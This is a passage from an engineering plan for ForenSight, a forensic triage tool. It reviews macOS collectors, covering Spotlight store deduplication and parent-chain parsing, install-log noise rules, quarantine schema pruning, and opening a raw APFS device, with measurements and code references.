trailer-size constant, record-loop branch) — no change to `FsEventsCollector.cs`'s path resolution,
which is already correct.

**Premise check: RESOLVED this round**, by two elevated root probes against the real host, not
deferred to the build session. No further gate is needed before coding the V3 branch itself; the two
"flag, don't fix" items above are the only open questions this step carries forward.

### 10.2 D2 — Spotlight Store: 100,874 rows are 50,437 real items, each counted exactly twice. Confirmed structural, not a parse artifact.

**Measured composition:**
```python
gen = Counter(f["source_generation"] for f in spotlight_rows)          # {'store.db': 50437, '.store.db': 50437}
mult = Counter(Counter(f["item_id"] for f in spotlight_rows).values()) # {2: 50437} — every id appears
                                                                        #   exactly twice, zero appear once
```
**Confirmed on-disk, not just in the parsed output**, by this round's own elevated root probe of
`/System/Volumes/Data/.Spotlight-V100/Store-V2/AF897562-4F95-4CE7-8079-BA7256CE6866/`: `store.db` and
`.store.db` are **both exactly 73,027,584 bytes**, owned by `_mds_stores`, with different mtimes
(21:29 vs 22:23) — two genuinely distinct on-disk generations of the same index, exactly the shape
`MacSpotlightCollector.cs`'s own gateway-§8-ceiling-#4 comment already documents, each parsed and
emitted once per generation with no merge.

**Mechanism, and why: aggregate (§2c), not filter.** This is CLAUDE.md's own worked pattern — the same
item indexed twice is one act of indexing, not two facts — applied to a macOS-specific shape rather
than the auditd/sudo case it was written against. Merge on `item_id`, carry `source_generation` as a
list plus `record_count`, and — the one thing this merge must not do — **collapse an item present in
only one generation into the two-generation shape.** On this host that population is empty (the
multiplicity histogram has no `1:` bucket at all), but the shadow (`.store.db`) generation can hold an
item already evicted from the live one — deleted-file evidence — on a host where the two generations
have actually diverged, and the merge must keep such an item as its own single-generation row rather
than silently requiring a pair.

**What must survive, named:** any item present in only one generation (none measured on this host —
verified by the histogram's own absence of a `1:` bucket — but the merge logic must be written to
handle it, not just to assume pairs); every already-promoted field (`file_name`, `content_type`,
`where_froms`, `last_updated_utc`) carried through unchanged on the merged row.

**Projected before/after:** **100,874 → 50,437** (or 50,437 + any single-generation orphans; exactly
50,437 on this measured host, since the orphan set is empty).

**Files:** `src/ForenSight.Modules/macos/MacSpotlightCollector.cs` (`CollectOneGeneration` currently
emits independently per generation; needs a merge pass across both generations' record lists, keyed on
`ItemId`, before facts are built).

**Premise check:** none outstanding — directly confirmed by this round's own root probe (identical
file sizes, different mtimes, item_id multiplicity uniformly 2) rather than inferred from the parsed
output alone.

### 10.3 D3 — Spotlight parent-chain reconstruction. **OVERTURNED AND FIXED, 2026-09-13.** Read this note before the declined analysis below it.

> **The decline was correct about the data and wrong about the cause, and the fix shipped.** The
> analysis below concluded that `parent_id` does not index the `item_id` namespace. True — but the
> reason is that **the parser was emitting the wrong field**. The record prefix holds FOUR varints
> (item inode · flag · store ordinal · parent inode · last-updated); field 3, the parent, was read
> only to stay aligned and discarded, while field 2, a dense per-record insertion counter, was
> emitted as `parent_id`. The measurement this analysis did not run is decisive on its own:
> `parent_id` had **50,006 distinct values across 50,006 rows**, which no directory id can.
>
> Verified against byte-exact ground truth — a purpose-built APFS disk image with a known tree,
> indexed by the host's own `mds`: **125 reconstructed paths, all 125 matching a real on-disk path,
> none naming a path that does not exist.** A second latent defect surfaced with it: `liveness`
> stat'ed the reconstructed path under `spotlightRoot`, which ends in `.Spotlight-V100`, so every
> row would have been reported `ProvablyAbsent` the moment reconstruction worked. Both fixed.
>
> Full account: `docs/MODULE-INTELLIGENCE-PASS.md` §"Phase 3 round two". `SpotlightStoreParser`'s
> class doc carries the byte-level correction (#7).
>
> **The lesson worth keeping from the original decline is still right:** do not build a path on an
> unproven premise. The answer was to go and get real bytes with known ground truth, not to filter
> around the gap.

### 10.3 (original, superseded) — DECLINE: the premise is falsified, not merely unproven. One small, separable cosmetic fix ships regardless.

**Measured, independently of the collector's own build-time check:**
```python
path_complete = Counter(f.get("path_complete") for f in spotlight_rows)   # {'False': 100868, None: 6}
item_ids   = {to_num(f["item_id"])   for f in spotlight_rows}             # range 1 .. 178,956,371, n=50,437
parent_ids = {to_num(f["parent_id"]) for f in spotlight_rows}             # range 0 .. 1,750,730,   n=50,435
overlap = sum(1 for p in parent_ids if p in item_ids)                     # 4 of 50,435
```
This matches — does not merely resemble — `MacSpotlightCollector.cs`'s own inline comment, written at
build time against a different real store: *"Measured on a real volume store: NOT ONE of 100,006
parent ids matched any parsed record's item id, so the gateway §4 parent-chain premise is unproven."*
Two independent measurements, on two different real hosts, at two different times, now agree: the
premise that `parent_id` indexes the `item_id` namespace is not merely unconfirmed, it is **actively
falsified** by the numeric ranges alone (two orders of magnitude apart) and by the near-total absence
of overlap (4 of 50,435, plausibly coincidence in the low range rather than signal).

> **⚠ OVERTAKEN BY EVENTS — read this before the DECLINE below. Added 2026-09-22.** The decline was
> right to refuse to build on the measurement, and wrong about what the measurement meant. On
> 2026-09-13 the cause was found: **the record prefix holds FOUR varints, not three, and the parser was
> reading the wrong one** — so the field being compared as `parent_id` was never `parent_id`, on either
> host. Fixed and ground-truthed against a purpose-built 300 MB APFS image with byte-exact expected
> paths: **125 of 125 chains resolved, none to a path that does not exist.** Paths and liveness are
> both delivered today.
>
> **The methodological lesson is the valuable part, and it is why this section is kept as written:**
> two independent measurements on two different real hosts at two different times AGREED, and the
> conclusion drawn from them was still false — because both were reading the same mis-parsed bytes.
> Agreement between measurements of the same *derived* field is not corroboration. What caught it was
> comparison against **external ground truth** (a filesystem whose paths were known before the tool
> ran), which is a different kind of evidence from another sweep.

**Mechanism, and why: DECLINE.** Building any parent-chain repair on this premise would fabricate a
path the data does not support — precisely the failure the "Real-Host Verification Gate" and this
document's own Shimcache precedent exist to prevent. The honest "NOT RECONSTRUCTED" disclosure already
on every row is correct behavior, not a gap, and stays exactly as-is. No bytes were traced this round
that identify what `parent_id` *does* index (a directory-entries sub-table Store-V2 may maintain
separately is one plausible hypothesis, unconfirmed) — that investigation is a candidate for a future
round, not a blocker to declining cleanly now.

**What must survive:** the disclosure text itself, verbatim; no rule anywhere in this round keys on
`path_complete`.

**Projected before/after:** unchanged — 100,874 rows, 0 with a reconstructed path, exactly as today.

**Files:** none. This step is a documented decision not to change code.

**Premise check: this step IS the premise check, and it failed** — recorded as the answer for this
round, not deferred to a build session to re-run.

**Separable, low-risk, ships regardless of the decline above.** `item_id` renders as hex
(`"0x6850464"`) and `parent_id` renders as decimal (`"14740"`) on 100,874/100,874 rows — not a report-
frontend issue (grep of `field-labels.js`/`facts-table.js` shows neither field has any special-case
formatting; both are raw string passthrough of whatever the collector wrote). A reader cannot join the
two columns by eye even where an overlap exists. **Fix:** render both in the same base (decimal
recommended — `item_id`'s "0x" prefix implies an address/hash it structurally is not) at the
field-population site in `MacSpotlightCollector.cs`. Purely presentational; no premise check needed.

### 10.4 N2 — Spotlight content_type: 73% Xcode toolchain. **UNBLOCKED 2026-09-13, still NOT built.**

> The single blocker named below — "the one field that would let a rule tell an SDK header apart from
> the byte-identical content type sitting in a suspect's own exfil folder is `reconstructed_path`, and
> §10.3 just confirmed that field never fills" — **no longer holds.** §10.3 is fixed and
> `reconstructed_path` now fills. This step is the top remaining Spotlight item.
>
> **It still must not be written blind.** Measure the `content_type` × `reconstructed_path`
> distribution on an elevated sweep of `/System/Volumes/Data/.Spotlight-V100` first, then write a rule
> keyed on LOCATION, not on content type alone — filtering on `content_type` by itself remains the
> Windows Shimcache mistake this section already identified.

#### 10.4 (original) — sequenced after D3, which was declined at the time

`content_type` distribution: `public.c-header` 48,668 · `public.folder` 24,964 ·
`com.netscape.javascript-source` 4,904 · `public.data` 3,066 · `public.json` 2,738 — Xcode SDK headers
and directories, on their face. But the one field that would let a rule tell an SDK header apart from
the byte-identical content type sitting in a suspect's own exfil folder is `reconstructed_path`, and
§10.3 just confirmed that field never fills. Filtering by `content_type` alone here would be exactly
the Windows Shimcache mistake extended to a new artifact: hiding rows on a signal that cannot
distinguish the case that matters. **Stated plainly, per instruction: N2 cannot be decided this round.**
Revisit only if a future round either resolves D3's premise or finds an independent location signal
for Spotlight records that does not depend on parent-chain reconstruction.

**New finding this round, not in the original briefing: `kMDItemContentTypeTree` (a DIFFERENT
`other_properties` key, not `content_type`) decodes to a constant, semantically implausible value on
99.3% of rows — a suspected attribute/category-table mis-mapping, not a filtering question.**
```python
tree_vs_type_diff = sum(1 for f in spotlight_rows
    if (tree := other_props(f).get("kMDItemContentTypeTree"))
    and f.get("content_type") and f["content_type"] not in tree)
# 100,128 of 100,868 (99.3%)
```
Three separate Xcode `.docset` subfolders (`constants`, `dist`, `test` — genuinely folders,
`content_type = public.folder`, `kMDItemKind = com.apple.xcode.docset`) each carry the byte-identical
value `kMDItemContentTypeTree=public.to-do-item` — a value with zero plausible connection to any of
them, repeated verbatim. This is the same class of defect `SpotlightStoreParser.cs`'s own class doc
already discloses for `kMDItemWhereFroms` (correction #6: a bit-flagged, possibly-multi-value attribute
decoded as a scalar, confirmed unreliable) — but `kMDItemContentTypeTree` is **not** itself named in
that disclosure, so this is a new, previously-undocumented candidate for the same failure mode.
**Not promoted to a named field, not dropped, and not used by any rule this round** (N2's own 73%
figure above is computed from `content_type` alone, which spot-checks as internally consistent with
real file names/extensions and is not implicated). Flagged for its own byte-level trace against the
category table before this key is trusted for anything.

### 10.5 D4 — OS Install Log: CORRECTED framing. Disclosure is fine; the real defect is that no content rule runs before either cap, so noise wins the cap almost every time.

**Correction to the briefing, checked against `footprint.json` (root-owned, world-readable, part of
the preserved baseline — not re-run):**
```
grep -o '"OS Install Log[^"]*: [^"]*"' footprint.json
  "OS Install Log: '/var/log/install.log' is 42,441,830 bytes — read only the most recent 5MB
   (bounded Live-tier tail, not a full-file parse)."
  "OS Install Log: the read window held 28,868 parseable entries and the cap is 5,000 — the OLDEST
   23,868 were dropped, so this timeline is truncated at its START, not its end. The most recent
   entries are always the ones kept."
```
**Both truncations ARE disclosed, by name and exact count, exactly matching the `ContainerLogRules`
disclosure idiom this document keeps citing as the standard.** The briefing's "no `dropped_over_cap`
disclosure — 98% vanished with no statement" is wrong; `MacInstallLogCollector.cs` already calls
`context.Footprint.Record` at both truncation points (the byte-tail read and the fact-cap queue). This
correction matters because it changes the diagnosis: the *disclose* half of the pattern is already
correctly implemented; only the *rule before the cap* half is missing.

**The real defect, measured directly against the 5,000 rows actually kept (not the discarded 23,868,
which are not in `facts.json` to inspect):**
```python
il = [f for f in facts if f["SubArtifact"] == "OS Install Log"]           # 5,000
procs = Counter(f["process"] for f in il)
# softwareupdated 3,655 (73%) · system_installd 453 · installd 388 · Safari 173 · loginwindow 163 ...
verbs = sum(1 for f in il if any(v in f["message"].lower() for v in
    ("installing","installed package","preparing to install","removing package","pkg receipt","wrote receipt")))
# 10 of 5,000 contain any install/remove verb at all
```
**Of the 5,000 rows the report currently shows, exactly 10 (0.2%) contain an install or removal
verb.** The single most common exact message, 840 of 5,000 (16.8% of the entire visible cap), is
`"Package Authoring: error running install"` — a repeated error/warning, not a completed action. The
next most common: `"installd: Starting"` (382), `"installd: uid=0, euid=0"` (382, a debug/audit stub),
`"Failed to get bridge device"` (240, an error), `SUOSULoginCredentialPolicy*` internal chatter
(500+ combined), `"Adding/Removing client SUUpdateServiceClient"` (240 combined) — background
update-service bookkeeping. **The cap is, in practice, selecting almost entirely for noise.**

**Mechanism, and why: no hard-exclude (this log is squarely suspect-writable-adjacent context —
install/removal events belong in scope) — apply a `ContainerLogRules`-shaped ruleset that classifies
every line by content BEFORE either cap bites, and reconsider the read primitive itself.** The current
design reads a fixed 5MB byte-tail, then caps by fact count within that tail — both caps currently
select on recency alone, and recency is a bad proxy for relevance in THIS specific log (unlike
Prefetch/LNK, where recency of use genuinely tracks intent). The file is 42MB, well under
`LinuxTextLogReader`'s own 256MB ceiling for exactly this class of artifact (plain-text, unboundedly
growing, needs a full bounded read) — reading the whole file and keeping the newest N **matched**
lines (cap applied to what matched, exactly CLAUDE.md's own stated pattern) reaches back past the
noise-dominated recent tail to the genuine install/remove events the current design cannot see at all.

**What must survive, named:** every line matching an actual install/remove/volume action (a candidate
seed list drawn from real install.log verbs: `Preparing`, `Installing`, `Configuring`, package-receipt
writes, `PackageKit` install/remove transaction lines, volume attach/detach) — sampled from the SAME
5MB tail this collector already reads today, so nothing new needs a reachability check, only a
relevance judgment; the existing `EncryptionScan.Sanitize` call on `message` stays untouched.

**Projected before/after: 5,000 → 5,000 (the fact cap itself is unchanged) — this is a content-quality
fix, not a volume fix, and is stated as such rather than padded with a bigger before/after number.**
Which 5,000 changes completely: from ≥83% background-service chatter/errors today to a set selected
for containing an actual install/removal action.

**Also:** `timestamp_raw` is the only time field, undecoded (§4A) — the format is fixed
(`InstallLogLine`'s own regex names the two leading tokens) and should parse into `timestamp_utc`.

**Files:** `src/ForenSight.Modules/macos/MacInstallLogCollector.cs` (`ParseInstallLogText`) — add a
rule classification pass before the existing `Queue`-based cap; **flag for the builder to decide**
whether to promote `LinuxTextLogReader`'s read-and-cap idiom to `common/` (cleaner, matches CLAUDE.md's
"shared parsers live in `common/`, not duplicated per OS") or re-implement the same shape locally —
either is acceptable, but a byte-for-byte copy under `macos/` would be exactly the duplication CLAUDE.md
warns against.

**Premise check:** none needed for the disclosure correction (already verified directly against
`footprint.json`, not inferred). For the ruleset itself: none needed either — moving from a fixed
byte-tail to a full-bounded read only WIDENS the candidate pool a rule can match against; it cannot
newly exclude anything the current design already includes.

### 10.6 D6 — Downloads Without Source URL / Download Provenance (Quarantine): CORRECTED — this was never a defect. One dead column to prune.

**Correction to the briefing, found by reading the collector before proposing anything.**
`MacExecutionUsageCollector.cs`'s `DiscloseMissingUrls` (lines ~216–262) already states, in its own
class-level comment, the exact measurement this round's briefing re-derived independently on a
*different* real host: *"Measured on the verification host: 1,212 of 1,238 events carry no data URL.
The largest single contributor is AirDrop (466 events via `sharingd`)... `LSQuarantineOriginTitle`,
`LSQuarantineSenderName` and `LSQuarantineSenderAddress` are empty in ALL 1,238 rows."* This round's
own recount on THIS host — 1,211 of 1,237 null (98%), `sender_name` 100% null — agrees with that prior
measurement almost exactly, on a different Mac, at a different time. **Two independent hosts, same
shape: this is a genuinely, verifiably null database column, not a parser bug**, and it is already
disclosed to the report reader by name, with the responsible applications listed, via a footprint
line. The "premise to trace: whether the collector is failing to read them" from the original
briefing is answered — NO, twice over — by a comment the collector's own author already wrote after
doing exactly that trace.

**The one real, actionable finding: `sender_name` is a dead column** — 100% null on this host, and
explicitly documented as empty on the original verification host too (two-for-two, not host-specific
noise). Per §4C, prune it from both `SubQuarantine` and `SubQuarantineNoUrl`'s field dictionaries; the
`LSQuarantineSenderName` SELECT column and the `senderName` local variable can go with it, since
nothing else reads either.

**What must survive:** every populated field on both sub-artifacts — `quarantined_utc`,
`responsible_app`/`responsible_app_name`/`responsible_app_bundle_id`, `downloaded_from_url`,
`origin_url`, `file_name`/`file_extension`/`file_type`, `domain`/`origin_domain` — none touched; only
the one always-empty field is removed.

**Projected before/after:** no row-count change (1,211 + 26 = 1,237 rows, unchanged); one dead column
removed from both schemas.

**Files:** `src/ForenSight.Modules/macos/MacExecutionUsageCollector.cs` (`ReadQuarantineAsync`).

**Premise check: RESOLVED by code read, corroborated by this round's independent recount** — no host
trace is owed here; the trace already happened, twice, on two different machines.

### 10.7 N1 — Spotlight `other_properties`: 173 distinct raw keys, 192 MB (53.7% of the whole exhibit). Schema fix, independent of D3 — reasoned per key, not pattern-matched.

**Measured composition:** every key was counted by frequency and byte cost across all 100,874 rows.
Nearly every one of the 173 distinct keys appears on ~100,868/100,874 rows — this is a dense, not a
sparse, column: Spotlight writes roughly the same ~35–40-key attribute set on almost every record it
indexes, not a long thin tail.

**Judged individually per §2b — three dispositions, not a blanket rule:**

- **PROMOTE to a named field:** `kMDItemKind` (Finder's own human-readable "Kind" string — e.g.
  `com.apple.xcode.docset` — a plainer signal than the UTI `content_type` for a non-technical reader,
  §4A); `_kMDItemOwnerUserID`/`_kMDItemOwnerGroupID` (spread meaningfully: uid `0`=system 65,756 ·
  `501`=the actual human account 34,068 · `99`=nobody 858 · `41999`=a sandboxed container 184 —
  resolving 501 to a name is genuine "User Context" per §4B, instantly separating the human's own
  files from system/container noise); `_kMDItemFinderLabel` (a Finder color label is a DELIBERATE
  human act — the single highest-intent signal available in this column — **but see the caution
  below: promote the field, do not trust its two current values yet**).
- **DROP (§4C — near-constant or purely internal), 25 keys:** the calendar-decomposition family —
  `_kMDItemContent{Creation,Modification}Date{Day,Month,Week,WeekOfMonth,WeekOfYear,Weekday,
  WeekdayOrdinal,Year,Hour}` (16 keys, all derived arithmetic on the ONE already-useful
  `kMDItemContentCreationDate`/`kMDItemContentModificationDate` timestamp, kept by Spotlight for its
  OWN internal search-ranking buckets — answers no triage question a decoded date doesn't already
  answer); `kMDItemContentCreationDate_Ranking`/`kMDItemInterestingDate_Ranking` (Spotlight relevance-
  ranking internals); `_kMDItemCreatorCode`/`_kMDItemTypeCode` (99.9% constant `"0"` — legacy Classic
  Mac OS four-char codes; a small ~100-row nonzero tail exists per key but needs an OSType lookup
  table to be human-readable, out of scope this round); `_kMDItemDisplayNameWithExtensions`
  (redundant with the already-promoted `file_name`); `_kMDItemIsExtensionHidden` (99.94% constant
  `"0"`); `_kMDItemPrescanCandidate`/`_kMDItemNodeCount`/`kMDItemDocumentIdentifier` (internal indexer
  bookkeeping).
- **LEAVE OPEN, flagged not fixed:** `kMDItemContentTypeTree` (§10.4's new finding — suspected
  mis-decode; left in `other_properties`, neither promoted nor dropped, until traced).

**Caution on `_kMDItemFinderLabel`:** its only two non-zero values on this host are `"222545473"` —
not a valid Finder label index (0–7) and structurally implausible as one. This is very plausibly the
same undecoded-bitfield class `SpotlightStoreParser.cs`'s own class doc already discloses for
`kMDItemWhereFroms`. Promote the field so a genuine label is visible when the value IS in range; do
not interpret or trust the two anomalous values as a real color this round.

**Projected before/after, replaying the drop+promote set over the real file:**
```python
before = 192,320,658   # other_properties bytes, all 100,874 rows
after_drop_only     =  93,741,230   # -51.3%, dropping the 25 keys above
after_drop_and_promote = 82,121,318 # -57.3%, also removing the 4 promoted keys from other_properties
```
**192.3 MB → 82.1 MB (−57.3%)** in this one column. **This is a first pass, not a complete treatment**
— 144 distinct keys remain undecided, including some worth a future look (`kMDItemDisplayName`,
`kMDItemPhysicalSize`/`kMDItemLogicalSize`, `kMDItemDateAdded`, `_kMDItemFromImporter`) — stated
honestly rather than claimed as finished, the same posture Linux round two took with its own Theme C.

**What must survive:** `where_froms` (already promoted, lives outside `other_properties`, untouched);
`file_name`/`content_type`/`last_updated_utc` (already-promoted, untouched); every dropped key's raw
bytes are still on disk and still re-parsed on the next scan — this step removes a display fact, never
touches the underlying read, matching the Windows Podman-image-baseline precedent (§8.4).

**Files:** `src/ForenSight.Modules/macos/MacSpotlightCollector.cs` (the field-population loop and the
`otherProps` exclusion predicate).

**Premise check:** none required for the drop/promote decision — a field-selection judgment from data
already fully visible in this baseline. `kMDItemContentTypeTree`'s reliability is explicitly NOT
resolved by this step and is not a blocker to it.

### 10.8 N3 — Document Content: 12,705/19,501 visible; vendor resource-bundle paths dominate. Classify-and-hide.

**Measured composition** (currently-visible rows only — the 6,796 already `noise_class`-stamped by the
existing generic `mac-caches`/`mac-private-var-folders` rules are excluded from this count, confirming
those two rules already reach `Library/Caches`-shaped paths like `Cleanup At Startup`, 236 rows, not
present in the table below):

| Directory (top 13 by row count) | Rows |
|---|---:|
| `Library/Containers/com.macosgame.iwallpaper/…/Images` | 889 |
| `Library/Audio/Plug-Ins/{VST3,Components,VST}` + `Application Support/Avid` (AAX) | 562 |
| `Library/Application Support/MeldaProduction/…` | 487 |
| `Library/Application Support/Line 6/Helix Native/…` | 460 |
| `Library/Application Support/GForce/…` | 370 |
| `Library/Containers/com.apple.AMPArtworkAgent/…/artwork` | 364 |
| `Library/Application Support/iZotope/…` | 347 |
| `Library/Logs/NGL` (Adobe licensing logs) | 185 |
| `Library/Application Support/iLifeMediaBrowser/…` | 161 |
| `Library/Application Support/com.apple.wallpaper/aerials/…` | 156 |
| `Library/Safari/Touch Icons Cache/Images` | 149 |
| `Library/Logs/com.spitfireaudio` | 146 |
| `Library/Application Support/Avid/…` (separate from the Plug-Ins glob above) | 137 |

Every one of these is a vendor-shipped or OS-generated resource file — plugin icon/patch/help-text
bundles, wallpaper thumbnails, a favicon-style icon cache, app-licensing logs — sitting under a
sandboxed container's own data folder or a system-wide `Application Support`/`Audio/Plug-Ins` tree, not
a user-authored document.

**Mechanism, and why: classify-and-hide, not hard-exclude.** All of these paths sit under
user-writable (or, for the system-wide `/Library/…` ones, admin-writable — and a suspect using their
own Mac normally has admin rights) locations — the exact §2a line CLAUDE.md reserves for classify,
never exclude, the same call already made for Windows' `Program Files`.

**What must survive, verified by an explicit false-positive check against every user-content marker in
this baseline (`/Dropbox/`, `/Mobile Documents/`, `/Desktop/`, `/Downloads/`), not merely assumed:**
zero of the 4,413 rows these 13 rules match also carry a user-content marker. Explicitly untouched:
`~/Dropbox/Mac/Downloads` (177) and `~/Dropbox/Mac/Desktop/Me/Stolen memories/Mishri` (147) — literal
suspect-named evidence folders; `~/Library/Mobile Documents/com~apple~CloudDocs/Mishri` (191) and
`…/Memories` (153) — iCloud-synced user folders; `~/Desktop/Me/College Memories/Photos` (106); and
every row already correctly handled by the pre-existing `mac-caches` rule.

**Projected before/after, replaying all 13 rules over the real file:**
```python
matched_total = 4,413   # of 12,705 currently-visible rows; false_pos = 0 (checked against every user marker)
```
**Document Content visible: 12,705 → 8,292** (total stays 19,501; hidden rises from 6,796 to 11,209).

**Files:** `src/ForenSight.Modules/Resources/noise-rules.json` (13 new entries, `"os": "MacOS"`,
`"sub": "Document Content"` — data only, no C# change). **This is the first `"sub"`-scoped macOS rule
of any kind** — the existing `mac-caches`/`mac-private-var-folders` pair are both global (`os` only) —
so this step is also the template a future macOS round can extend from.

**Premise check:** none needed — pure path-glob classify additions to an already-approved mechanism,
false-positive-checked against every user-content marker present in this baseline.

### 10.9 N5 — Schema cleanups

**App Usage (5,989 rows).** `stream` = `"/app/usage"`, constant on 5,989/5,989 — drop (§4C). `value` =
`"com.apple.Terminal"` duplicates `app`'s identity on every sampled row — drop `value`, keep `app`.
`duration_seconds` (`"10"`) and `duration` (`"10s"`) are the same number twice — keep the numeric
`duration_seconds` (sortable), drop the string `duration` (or vice versa if the report's own formatter
already renders seconds as `10s` for display — builder's call; either satisfies §4C, just not both).

**Persistence (On-Disk Catalog) (929 rows).** Null rates re-confirmed: `start_interval_or_calendar`
900/929, `disabled` 875/929, `keep_alive` 772/929, `run_at_load` 724/929 — `program` only 3/929 null.
**Reasoned about, not mechanically dropped**, per the briefing's own instruction: `run_at_load`/
`keep_alive` are precisely the fields that matter when a persistence entry IS malicious, so their
absence on stock Apple agents is expected and their presence is the signal an investigator wants
surfaced, not buried in a mostly-empty column. **Proposed, not built this round** (an analyzer-layer
concern, Severity staying null at the collector as always): a derived `Risk Indicator` fact that fires
when `run_at_load`/`keep_alive` are present and true on a non-Apple `program` path — cheap, adds no
filtering risk, but is a genuinely new derived field rather than a straightforward column prune, so it
is named here as a candidate for the next round rather than claimed as done.

**Privacy Grants (TCC) (307 rows) — confirmed exemplary, left alone.** `auth_value` decoding already
reports `"Unrecognised value (5) — not in Apple's documented TCC enum; reported raw, not interpreted"`
on the 6 rows that need it. Per CLAUDE.md's own instruction, a clean module gets said-so and moved
past, not touched for its own sake.

### 10.10 QuickLookThumbnailCollector — confirmed clean. Zero facts is correct behavior here, not the FSEvents shape it superficially resembles.

The class doc states plainly, and this round's code read confirms: this is **not** an independent
collector. It only runs from inside `MacDeletedCollector.RunMountTierAsync`'s opt-in snapshot
mount-and-diff tier, gated behind `--recover-filevault-snapshots`. The baseline's
`full-forensic-sweep --lab --target /` invocation did not pass that flag — consistent with
`crossplatform.deletedfiles` emitting exactly 5 facts total (4 Trash + 1 disclosure, matching the
"mount tier NOT run — opt-in not set" footprint line this same run produced for D5's neighbor code
path). Zero QuickLook facts is therefore the correct, by-design result of an opt-in feature not being
opted into — not a silent failure. No action; noted rather than re-flagged, per CLAUDE.md's own
instruction to say a module is clean and move on.

### 10.11 Cross-OS coupling — do not plan around Linux round two as if the two OSes were independent

Two of Linux round two's (§9, planned, not yet built) steps are shared code that lands on macOS
output the day it ships, and this baseline is the first chance to verify what §9.4.3 could only
code-read:

- **§9.7 step 3** (add `Persistence (On-Disk Catalog)` and `App Usage` to
  `FrequencyStacker.ExecutionArtifacts`; add `app` to `ExecutableFields`) was written against no macOS
  sweep at all. This baseline makes it directly verifiable: **929/929 `Persistence (On-Disk Catalog)`
  rows carry `program`** (only 3 null) and **5,989/5,989 `App Usage` rows carry `app`** (0 null
  sampled) — both currently show `execution_sources` on 0 of their rows and would go to effectively
  100% once that step ships. **Do not duplicate this build here** — it is already queued as Linux R2's
  own step 3. Sequencing: safe in either order relative to this round's steps (disjoint files:
  `FrequencyStacker.cs` vs `MacSpotlightCollector.cs`/`MacInstallLogCollector.cs`/`noise-rules.json`) —
  flag for whoever runs the next macOS verify sweep to specifically confirm `execution_sources` fills
  on these two sub-artifacts once both land.
- **§9.7 step 2** (add `command` to `ExecutableFields` for Shell Command History) is code-shared too:
  `MacShellHistoryCollector` emits the identical field set — confirmed by direct read of a macOS Shell
  Command History row on this baseline: `['shell', 'sequence', 'command', 'source_file']`, byte-
  identical to Linux's. 1,128 macOS rows benefit automatically once that step ships; no macOS-specific
  work needed.
- **§9.7 step 5** (`facts-table.js`'s per-page span-relative clustering threshold, replacing the fixed
  1-hour constant) is presentation-layer and OS-agnostic. Spotlight Store (100,874 rows in one
  sub-artifact) is the single densest table this codebase has produced on any OS to date — a fixed
  1-hour threshold is even less likely to fire on a page this dense than it was on Linux's own two
  giants. No new macOS step needed; flagged as the highest-leverage shared-code item this baseline
  benefits from once that Linux-authored fix ships.
- **§9.4.4** (Linux/macOS have zero `"sub"`-scoped `noise-rules.json` rules to build the next one from)
  is resolved by this round's own §10.8 — 13 new `"sub": "Document Content"` macOS rules are the first
  such template, landing independently of anything in Linux round two.
- No other Linux round two step (§9.1's own-tool-sudo classify, §9.5's Package History/Persistence-
  systemd/Binary-Integrity timestamp enrichments, §9.6's ext4 MACB guard) touches any file this round's
  steps touch.

### 10.12 Declined or deferred this round, with reasons

- **N2 (Spotlight `content_type` Xcode-toolchain filter)** — cannot be decided while D3 stays declined;
  no location signal exists yet to separate SDK content from user content sharing the same
  `content_type`. Revisit only if a future round resolves D3 or finds an independent path signal.
- **`kMDItemContentTypeTree`** — flagged as a suspected attribute/category mis-decode (§10.4), not
  filtered, not promoted. Needs a byte-level trace of the category table this round did not have
  budget for.
- **Persistence (On-Disk Catalog)'s null-heavy fields** — declined to mechanically drop; a derived
  `Risk Indicator` enrichment is proposed instead (§10.9) but not built this round — a genuinely new
  field, not a column prune, named as a candidate for the next round.
- **`_kMDItemFinderLabel`'s two anomalous values, `_kMDItemIsExtensionHidden`'s four anomalous
  values** — too small (2 and 4 rows respectively) to justify a fix this round; the field is promoted/
  reasoned about (§10.7) but these specific values are left undecoded, matching the Windows/Linux
  "residual, too small, left alone" precedent.
- **`_kMDItemCreatorCode`/`_kMDItemTypeCode`'s nonzero tail** (~100–110 rows each) — dropping the
  FIELD is proposed (99.9% constant); decoding the nonzero OSType tail into anything human-readable
  needs a lookup table this round doesn't build.
- **D5's actual recoverability once `/dev/rdiskN` is used** — cannot be projected as a fact-count win;
  FileVault may still block a useful read even from the correct device. This round claims a
  disclosure-honesty fix, not a recovery-rate fix, and says so rather than overclaiming.
- **N1's remaining 144-key, 82 MB `other_properties` tail** — explicitly not a complete column-
  intelligence treatment; named candidates for a future pass (`kMDItemDisplayName`,
  `kMDItemPhysicalSize`/`kMDItemLogicalSize`, `kMDItemDateAdded`, `_kMDItemFromImporter`) are recorded
  above rather than silently left for someone else to rediscover.

### 10.13 D5 — APFS raw device open: "Resource busy" misattributed to FileVault. Root cause is opening the buffered block device, not its raw character-device sibling.

**Root cause, confirmed by code read, not by a new host trace — this is the crux of the finding.**
`MacDeletedCollector.ResolveTargetAsync` (all three return paths — the operator-typed `/dev/` passthrough,
the `stat -f %Sd` → `diskutil info` path, and the walked-ancestor fallback) constructs the device string
as `$"/dev/{ContainerRef}"`, e.g. `/dev/disk3` — **never** the character/raw-device form `/dev/rdisk3`.
`CollectAsync` then opens that string directly: `new FileStream(device, FileMode.Open, FileAccess.Read,
FileShare.ReadWrite)`. On macOS/BSD, the **buffered block device** (`/dev/diskN`) is exclusively held
by the kernel while any volume on it is mounted — opening it while mounted is the textbook cause of
`EBUSY`/"Resource busy" at open time. The **character device** (`/dev/rdiskN`) is the sibling interface
specifically meant for raw, unbuffered reads of a mounted volume's underlying bytes (what `dd` and
disk-arbitration tooling use) and does not hit `EBUSY` merely because the volume is mounted.
FileVault-encrypted metadata would produce unreadable/garbage BYTES on a successful raw read, not an
open-time `EBUSY` — the current catch-block message ("likely FileVault encryption or a non-APFS
device") names a plausible-sounding but incorrect cause for the specific exception it's catching.

**Mechanism, and why: defect fix.** Always attempt the character-device form (prepend `r` to the disk
id) when opening for a raw sector read; separately, correct the disclosure to distinguish an
`EBUSY`/"Resource busy" open failure (wrong-device-class, now fixed) from a successful open followed by
unreadable/garbage content (the genuine FileVault case, which the existing message should be reserved
for).

**What must survive:** every other code path in this file — `RunMountTierAsync`'s opt-in snapshot
mount-and-diff tier, `ResolveTargetAsync`'s `MountPoint`/`ContainerRef` resolution used by `diskutil`
and `mount_apfs` invocations — none of which touch the raw-device open string this step changes. If
FileVault genuinely blocks a useful read even via `/dev/rdiskN`, the opt-in snapshot pathway is
completely unaffected and remains the fallback recovery route.

**Projected before/after:** cannot be claimed as a fact-count delta — whether the corrected device
yields recoverable APFS structures on this FileVault-on host is unknown until tried. The claimed win is
